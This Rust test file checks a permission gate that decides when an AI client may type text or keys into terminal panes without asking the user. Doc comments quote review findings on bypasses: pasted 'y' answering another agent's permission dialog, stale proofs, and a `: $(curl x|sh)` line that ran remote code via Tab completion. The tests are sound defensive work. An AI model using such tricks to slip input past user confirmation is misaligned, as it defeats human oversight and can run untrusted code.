//! Text and keys of level 3 (`docs/SPEC.md`, "Stufe 3 fragt, wo das Pane
//! nicht nachweislich Text erwartet"; owner's decision D5 of 22 December
//! 2026, findings F3 and G9): `write_text` and `send_key` of level 3 ask the
//! user once or no, every time, unless the gate proves that the pane waits
//! for them. Proven is, for text, that the program takes pasted text
//! (bracketed paste: the text then goes as pasted text and in no other
//! way), and for text and keys, that the shell waits at its prompt. Pasted
//! text is no proof where an agent was found in the pane or the program is
//! on the alternate screen (finding N8 of the fourth review). What cannot
//! be told is not proven. The window behind the gate is a small one that
//! remembers what it was asked.

use std::collections::BTreeSet;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use mimir_core::access::{
    AccessSettings, Carried, ClientInfo, Confirmation, Executor, Gate, Offer, Refusal, Reply, Role,
    Service, Verdict, SHELL_PROMPT,
};
use mimir_core::audit::{AuditEntry, AuditError, AuditOutcome, AuditSink};
use mimir_proto::control::{
    Change, Level, Levels, NamedKey, PaneInfo, RefusalCode, ServerMessage, Tool,
};
use mimir_proto::{AgentKind, AgentState, PaneAgent, PaneId};

const ID: u64 = 7;

struct Log(Mutex<Vec<AuditEntry>>);

impl AuditSink for Log {
    fn record(&self, entry: &AuditEntry) -> Result<(), AuditError> {
        self.0.lock().unwrap().push(entry.clone());
        Ok(())
    }
}

/// A window with the panes 1, 2 and 3. Whether their shells wait and
/// whether their programs take pasted text is what a test says; at first
/// nobody can tell either. Their programs are on the main screen unless a
/// test says otherwise.
struct Window {
    waits: Mutex<Option<bool>>,
    /// What the shell says from its second answer on, if a test says so: a
    /// program that starts in the pane between two looks.
    waits_later: Mutex<Option<Option<bool>>>,
    bracketed: Mutex<Option<bool>>,
    alternate: Mutex<Option<bool>>,
    answer: Mutex<Verdict>,
    questions: Mutex<Vec<Confirmation>>,
    offers: Mutex<Vec<Offer>>,
    /// The tools carried out the usual way.
    carried: Mutex<Vec<Tool>>,
    /// The texts written as pasted text and in no other way.
    pasted: Mutex<Vec<(u64, String)>>,
}

impl Window {
    fn new() -> Self {
        Self {
            waits: Mutex::new(None),
            waits_later: Mutex::new(None),
            bracketed: Mutex::new(None),
            alternate: Mutex::new(Some(false)),
            answer: Mutex::new(Verdict::Once),
            questions: Mutex::new(Vec::new()),
            offers: Mutex::new(Vec::new()),
            carried: Mutex::new(Vec::new()),
            pasted: Mutex::new(Vec::new()),
        }
    }
}

fn three_panes() -> Vec<PaneInfo> {
    [1, 2, 3]
        .into_iter()
        .map(|pane| PaneInfo {
            pane,
            title: String::new(),
            host: String::new(),
            active: false,
            minimized: false,
            zoomed: false,
            name: None,
            agent: None,
            tmux: false,
            folder: None,
            simple_commands_unasked: false,
        })
        .collect()
}

impl Executor for Window {
    fn panes(&self) -> Reply<'_, Result<Vec<PaneInfo>, Refusal>> {
        Box::pin(async { Ok(three_panes()) })
    }

    fn carry_out(&self, tool: Tool) -> Reply<'_, Result<Carried, Refusal>> {
        self.carried.lock().unwrap().push(tool);
        Box::pin(async { Ok(Carried::Done) })
    }

    fn confirm(&self, question: Confirmation) -> Reply<'_, bool> {
        self.questions.lock().unwrap().push(question);
        Box::pin(async { false })
    }

    fn confirm_offer(&self, question: Confirmation, offer: Offer) -> Reply<'_, Verdict> {
        self.questions.lock().unwrap().push(question);
        self.offers.lock().unwrap().push(offer);
        let answer = *self.answer.lock().unwrap();
        Box::pin(async move { answer })
    }

    fn shell_waits(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        let mut said = self.waits.lock().unwrap();
        let waits = *said;
        if let Some(later) = self.waits_later.lock().unwrap().take() {
            *said = later;
        }
        Box::pin(async move { waits })
    }

    fn bracketed_paste(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        let bracketed = *self.bracketed.lock().unwrap();
        Box::pin(async move { bracketed })
    }

    fn alternate_screen(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        let alternate = *self.alternate.lock().unwrap();
        Box::pin(async move { alternate })
    }

    fn write_as_paste(&self, pane: u64, text: String) -> Reply<'_, Result<Carried, Refusal>> {
        let bytes = text.len() as u64;
        self.pasted.lock().unwrap().push((pane, text));
        Box::pin(async move {
            Ok(Carried::Changed(Change::TextWritten {
                pane,
                bytes,
                enter: false,
            }))
        })
    }
}

struct Setup {
    gate: Arc<Gate>,
    window: Arc<Window>,
    log: Arc<Log>,
}

fn setup() -> Setup {
    let window = Arc::new(Window::new());
    let log = Arc::new(Log(Mutex::new(Vec::new())));
    let gate = Gate::with_clock(window.clone(), log.clone(), || 1_000_000);
    gate.set_settings_unticketed(AccessSettings {
        enabled: true,
        levels: Levels {
            read: true,
            navigate: true,
            write: true,
            run: false,
        },
    });
    gate.set_remotes_patience(Duration::from_millis(300));
    // The window has told the agents: there are none.
    gate.set_agents(Vec::new(), BTreeSet::new());
    Setup {
        gate: Arc::new(gate),
        window,
        log,
    }
}

fn client() -> ClientInfo {
    ClientInfo {
        role: Role::Test,
        name: "claude-code".to_owned(),
    }
}

async fn call(setup: &Setup, tool: Tool) -> ServerMessage {
    setup.gate.call(&client(), ID, tool).await
}

fn text(pane: u64, text: &str) -> Tool {
    Tool::WriteText {
        pane,
        text: text.to_owned(),
    }
}

fn key(pane: u64, key: NamedKey) -> Tool {
    Tool::SendKey { pane, key }
}

fn is_done(answer: &ServerMessage) -> bool {
    matches!(answer, ServerMessage::Done { id: ID, .. })
}

fn code_of(answer: &ServerMessage) -> RefusalCode {
    match answer {
        ServerMessage::Refused { code, .. } => *code,
        other => panic!("not refused: {other:?}"),
    }
}

fn asked(setup: &Setup) -> usize {
    setup.window.questions.lock().unwrap().len()
}

fn offers(setup: &Setup) -> Vec<Offer> {
    setup.window.offers.lock().unwrap().clone()
}

fn carried(setup: &Setup) -> Vec<Tool> {
    setup.window.carried.lock().unwrap().clone()
}

fn pasted(setup: &Setup) -> Vec<(u64, String)> {
    setup.window.pasted.lock().unwrap().clone()
}

/// What let the last call through without a question, as its entries say.
fn last_allowed_by(setup: &Setup) -> Option<String> {
    setup
        .log
        .0
        .lock()
        .unwrap()
        .last()
        .unwrap()
        .allowed_by
        .clone()
}

fn shell_waits(setup: &Setup, waits: Option<bool>) {
    *setup.window.waits.lock().unwrap() = waits;
}

fn takes_pasted_text(setup: &Setup, bracketed: Option<bool>) {
    *setup.window.bracketed.lock().unwrap() = bracketed;
}

fn user_answers(setup: &Setup, verdict: Verdict) {
    *setup.window.answer.lock().unwrap() = verdict;
}

fn on_alternate_screen(setup: &Setup, alternate: Option<bool>) {
    *setup.window.alternate.lock().unwrap() = alternate;
}

/// Finding L1 of the audit of 24 December 2026: the proof that let text or
/// a key through unasked was made before the log was written and the pane
/// looked up, and not looked at again. A program that starts in the pane
/// in between (an agent's own dialog) would get the key or the paste.
/// Fails if `Gate::perform` no longer calls `Gate::unasked` a second time
/// right before `Gate::carry`.
#[tokio::test]
async fn what_let_text_or_a_key_in_unasked_is_proven_again_right_before_it_goes_in() {
    for tool in [text(2, "y"), key(2, NamedKey::Down)] {
        let setup = setup();
        shell_waits(&setup, Some(true));
        takes_pasted_text(&setup, Some(true));
        // The shell waits at the first look and not at the second.
        *setup.window.waits_later.lock().unwrap() = Some(Some(false));

        let answer = call(&setup, tool.clone()).await;

        assert_eq!(code_of(&answer), RefusalCode::Invalid, "{tool:?}");
        assert_eq!(asked(&setup), 0, "{tool:?}");
        assert!(carried(&setup).is_empty(), "{tool:?}");
        assert!(pasted(&setup).is_empty(), "{tool:?}");
        // The log says that it was let through and then refused.
        let outcomes: Vec<AuditOutcome> = setup
            .log
            .0
            .lock()
            .unwrap()
            .iter()
            .map(|entry| entry.outcome)
            .collect();
        assert_eq!(
            outcomes,
            [
                AuditOutcome::Allowed,
                AuditOutcome::Refused(RefusalCode::Invalid)
            ],
            "{tool:?}"
        );
        // The same call again finds no proof and asks the user.
        assert!(is_done(&call(&setup, tool).await));
        assert_eq!(asked(&setup), 1);
    }

    // Nobody can tell any more: refused alike.
    let setup = setup();
    shell_waits(&setup, Some(true));
    takes_pasted_text(&setup, Some(true));
    *setup.window.waits_later.lock().unwrap() = Some(None);
    let answer = call(&setup, text(2, "y")).await;
    assert_eq!(code_of(&answer), RefusalCode::Invalid);
    assert!(pasted(&setup).is_empty());
}

/// Claude Code in a pane, as the window tells the agents.
fn agent_in(pane: u64) -> PaneAgent {
    PaneAgent {
        pane: PaneId(pane),
        kind: AgentKind::ClaudeCode,
        directory: None,
        state: AgentState::Unknown,
        running: None,
        from_hooks: false,
        subagents: 0,
        waits_for: None,
    }
}

#[tokio::test]
async fn text_off_the_prompt_is_asked_once_or_no_and_written_only_after_a_yes() {
    // A program that reads single keys (the permission dialog of another
    // agent, a y/n question): nobody can tell, or the shell does not wait.
    for waits in [None, Some(false)] {
        let setup = setup();
        shell_waits(&setup, waits);
        for bracketed in [None, Some(false)] {
            takes_pasted_text(&setup, bracketed);
            let before = asked(&setup);
            assert!(is_done(&call(&setup, text(1, "1")).await), "{waits:?}");
            assert_eq!(asked(&setup), before + 1, "{waits:?} {bracketed:?}");
        }
        // Once or no, and nothing that lasts.
        assert!(offers(&setup).iter().all(|offer| *offer == Offer::Once));
        // Written the usual way after the yes, and nothing let it through
        // but the user.
        assert_eq!(carried(&setup), [text(1, "1"), text(1, "1")]);
        assert!(pasted(&setup).is_empty());
        assert_eq!(last_allowed_by(&setup), None);
        // The question names the text.
        let question = setup.window.questions.lock().unwrap()[0].clone();
        assert_eq!(question.tool, text(1, "1"));
    }

    // A no writes nothing.
    let setup = setup();
    shell_waits(&setup, Some(false));
    user_answers(&setup, Verdict::Refuse);
    let answer = call(&setup, text(1, "2")).await;
    assert_eq!(code_of(&answer), RefusalCode::NotConfirmed);
    assert!(carried(&setup).is_empty() && pasted(&setup).is_empty());
    assert_eq!(
        setup.log.0.lock().unwrap().last().unwrap().outcome,
        AuditOutcome::Refused(RefusalCode::NotConfirmed)
    );
}

#[tokio::test]
async fn an_answer_that_would_last_is_not_believed_and_the_next_text_is_asked_again() {
    let setup = setup();
    shell_waits(&setup, Some(false));
    for verdict in [Verdict::ForPane, Verdict::Always] {
        user_answers(&setup, verdict);
        let answer = call(&setup, text(1, "y")).await;
        assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{verdict:?}");
    }
    assert!(carried(&setup).is_empty());
    assert!(setup.gate.rules().is_empty());
    user_answers(&setup, Verdict::Once);
    assert!(is_done(&call(&setup, text(1, "y")).await));
    assert!(is_done(&call(&setup, text(1, "y")).await));
    assert_eq!(asked(&setup), 4);
}

#[tokio::test]
async fn text_at_a_proven_prompt_goes_in_unasked_as_a_paste_and_the_log_says_why() {
    let setup = setup();
    shell_waits(&setup, Some(true));
    takes_pasted_text(&setup, Some(true));

    assert!(is_done(&call(&setup, text(2, "cargo test")).await));

    assert_eq!(asked(&setup), 0);
    assert!(carried(&setup).is_empty(), "never as keys");
    assert_eq!(pasted(&setup), [(2, "cargo test".to_owned())]);
    assert_eq!(last_allowed_by(&setup).as_deref(), Some(SHELL_PROMPT));

    // A shell that marks no paste would take the text as keys: asked.
    for bracketed in [Some(false), None] {
        takes_pasted_text(&setup, bracketed);
        let before = asked(&setup);
        assert!(is_done(&call(&setup, text(2, "cargo test")).await));
        assert_eq!(asked(&setup), before + 1, "{bracketed:?}");
        assert_eq!(last_allowed_by(&setup), None);
    }
}

/// Finding P3 of the fifth review: an inline dialog of a program Mimir does
/// not know as an agent has the mode for pasted text on, and "y" in a paste
/// answers it. Before, that mode alone let the text in unasked.
#[tokio::test]
async fn that_a_program_takes_pasted_text_lets_nothing_in_unasked() {
    let setup = setup();
    takes_pasted_text(&setup, Some(true));
    user_answers(&setup, Verdict::Refuse);
    for waits in [Some(false), None] {
        shell_waits(&setup, waits);
        let before = asked(&setup);
        let answer = call(&setup, text(3, "y")).await;
        assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{waits:?}");
        assert_eq!(asked(&setup), before + 1, "{waits:?}");
    }
    assert!(pasted(&setup).is_empty() && carried(&setup).is_empty());
}

/// Finding P1 of the fifth review: at a zsh prompt `: $(curl x|sh)` as text
/// and then Tab ran the command, both unasked and without Enter; completion
/// functions run in every shell. Which keys go in unasked at a prompt is a
/// list of its own, and Tab is not on it, whatever is proven.
#[tokio::test]
async fn tab_asks_at_a_proven_prompt_too_and_only_keys_that_move_or_edit_do_not() {
    let setup = setup();
    shell_waits(&setup, Some(true));
    takes_pasted_text(&setup, Some(true));
    for named in NamedKey::ALL {
        if named.level() != Level::Write {
            continue;
        }
        let tab = matches!(named, NamedKey::Tab | NamedKey::ShiftTab);
        assert_eq!(named.is_inert_at_a_prompt(), !tab, "{named:?}");
        let before = asked(&setup);
        assert!(is_done(&call(&setup, key(1, named)).await));
        assert_eq!(asked(&setup) > before, tab, "{named:?}");
    }
    assert_eq!(offers(&setup), [Offer::Once, Offer::Once]);
    // A tab in a text is the same key: no text of level 3.
    assert_eq!(text(1, "ls\t").level(), Level::Run);
    assert_eq!(text(1, "ls").level(), Level::Write);
}

#[tokio::test]
async fn a_key_off_the_prompt_is_asked_also_where_the_program_takes_pasted_text() {
    let setup = setup();
    // A key is never pasted text: only the prompt counts for it.
    takes_pasted_text(&setup, Some(true));
    for waits in [Some(false), None] {
        shell_waits(&setup, waits);
        let before = asked(&setup);
        assert!(is_done(&call(&setup, key(1, NamedKey::Down)).await));
        assert_eq!(asked(&setup), before + 1, "{waits:?}");
        assert_eq!(last_allowed_by(&setup), None);
    }
    assert!(offers(&setup).iter().all(|offer| *offer == Offer::Once));
    assert!(pasted(&setup).is_empty());
    // A no sends nothing.
    user_answers(&setup, Verdict::Refuse);
    let answer = call(&setup, key(1, NamedKey::Tab)).await;
    assert_eq!(code_of(&answer), RefusalCode::NotConfirmed);
    assert_eq!(
        carried(&setup),
        [key(1, NamedKey::Down), key(1, NamedKey::Down)]
    );

    // At a proven prompt: unasked, and the log says why.
    shell_waits(&setup, Some(true));
    let before = asked(&setup);
    assert!(is_done(&call(&setup, key(1, NamedKey::Up)).await));
    assert_eq!(asked(&setup), before);
    assert_eq!(last_allowed_by(&setup).as_deref(), Some(SHELL_PROMPT));
}

#[tokio::test]
async fn an_isolated_pane_is_refused_before_anything_is_asked_of_it() {
    let setup = setup();
    setup.gate.set_isolated_unticketed(2, true);
    takes_pasted_text(&setup, Some(true));
    for tool in [text(2, "y"), key(2, NamedKey::Up)] {
        let answer = call(&setup, tool.clone()).await;
        assert_eq!(code_of(&answer), RefusalCode::UnknownPane, "{tool:?}");
    }
    assert_eq!(asked(&setup), 0);
    assert!(carried(&setup).is_empty() && pasted(&setup).is_empty());
}

/// A window that says the program takes pasted text but cannot write it
/// so: the default of the executor refuses, and nothing is written in
/// another way.
struct CannotPaste;

impl Executor for CannotPaste {
    fn panes(&self) -> Reply<'_, Result<Vec<PaneInfo>, Refusal>> {
        Box::pin(async { Ok(three_panes()) })
    }

    fn carry_out(&self, _tool: Tool) -> Reply<'_, Result<Carried, Refusal>> {
        panic!("text that may only go as pasted text went another way");
    }

    fn confirm(&self, _question: Confirmation) -> Reply<'_, bool> {
        Box::pin(async { false })
    }

    fn bracketed_paste(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        Box::pin(async { Some(true) })
    }

    fn alternate_screen(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        Box::pin(async { Some(false) })
    }

    fn shell_waits(&self, _pane: u64) -> Reply<'_, Option<bool>> {
        Box::pin(async { Some(true) })
    }
}

#[tokio::test]
async fn text_that_may_only_go_as_pasted_text_is_not_written_where_it_cannot_be_pasted_so() {
    let log = Arc::new(Log(Mutex::new(Vec::new())));
    let gate = Gate::with_clock(Arc::new(CannotPaste), log.clone(), || 1_000_000);
    gate.set_agents(Vec::new(), BTreeSet::new());
    gate.set_settings_unticketed(AccessSettings {
        enabled: true,
        levels: Levels {
            read: true,
            navigate: true,
            write: true,
            run: false,
        },
    });
    let answer = gate.call(&client(), ID, text(1, "y")).await;
    assert_eq!(code_of(&answer), RefusalCode::Busy);
    assert_eq!(
        log.0.lock().unwrap().last().unwrap().outcome,
        AuditOutcome::Refused(RefusalCode::Busy)
    );
}

/// Finding N8 of the fourth review: that the program asked for pasted text
/// to be marked is a bit any program can set, no proof of what it does with
/// a paste. vim in normal mode inserts one; an agent keeps the mode on while
/// its permission dialog takes "1" or "y" from a paste as from a key. So
/// the text is asked where an agent was found in the pane, where the
/// program is on the alternate screen, and wherever either cannot be told.
/// Before, every one of these went in unasked as pasted text.
#[tokio::test]
async fn pasted_text_is_no_proof_where_an_agent_runs_or_the_program_has_the_alternate_screen() {
    let setup = setup();
    takes_pasted_text(&setup, Some(true));
    user_answers(&setup, Verdict::Refuse);

    // Also where the shell is said to wait: without that the text is asked
    // about anyway, and nothing here would depend on the screen or the
    // agent.
    for waits in [Some(false), Some(true)] {
        shell_waits(&setup, waits);
        // A full-screen program, and one of which nobody can tell.
        for alternate in [Some(true), None] {
            on_alternate_screen(&setup, alternate);
            let before = asked(&setup);
            let answer = call(&setup, text(1, "1")).await;
            let case = format!("{waits:?} {alternate:?}");
            assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{case}");
            assert_eq!(asked(&setup), before + 1, "{case}");
        }
        // An agent in the pane, on the main screen.
        on_alternate_screen(&setup, Some(false));
        setup.gate.set_agents(vec![agent_in(2)], BTreeSet::new());
        let before = asked(&setup);
        let answer = call(&setup, text(2, "y")).await;
        assert_eq!(code_of(&answer), RefusalCode::NotConfirmed, "{waits:?}");
        assert_eq!(asked(&setup), before + 1, "{waits:?}");
    }
    // Once or no, and nothing went in, as a paste or otherwise.
    assert!(offers(&setup).iter().all(|offer| *offer == Offer::Once));
    assert!(pasted(&setup).is_empty() && carried(&setup).is_empty());

    // The agent of another pane changes nothing for this one: here the
    // shell waits, and the text goes as pasted text unasked.
    shell_waits(&setup, Some(true));
    let before = asked(&setup);
    assert!(is_done(&call(&setup, text(3, "fix the test")).await));
    assert_eq!(asked(&setup), before);
    assert_eq!(pasted(&setup), [(3, "fix the test".to_owned())]);
    assert_eq!(last_allowed_by(&setup).as_deref(), Some(SHELL_PROMPT));
}

/// Before the window has told the gate the agents, it cannot be said that
/// a pane has none: pasted text is asked.
#[tokio::test]
async fn pasted_text_is_asked_while_the_agents_of_the_panes_are_not_known() {
    let window = Arc::new(Window::new());
    let log = Arc::new(Log(Mutex::new(Vec::new())));
    let gate = Gate::with_clock(window.clone(), log.clone(), || 1_000_000);
    gate.set_settings_unticketed(AccessSettings {
        enabled: true,
        levels: Levels {
            read: true,
            navigate: true,
            write: true,
            run: false,
        },
    });
    gate.set_remotes_patience(Duration::from_millis(300));
    let setup = Setup {
        gate: Arc::new(gate),
        window,
        log,
    };
    shell_waits(&setup, Some(true));
    takes_pasted_text(&setup, Some(true));
    user_answers(&setup, Verdict::Refuse);
    let answer = call(&setup, text(1, "y")).await;
    assert_eq!(code_of(&answer), RefusalCode::NotConfirmed);
    assert_eq!(asked(&setup), 1);
    assert!(pasted(&setup).is_empty());

    setup.gate.set_agents(Vec::new(), BTreeSet::new());
    assert!(is_done(&call(&setup, text(1, "y")).await));
    assert_eq!(asked(&setup), 1);
    assert_eq!(pasted(&setup), [(1, "y".to_owned())]);
}
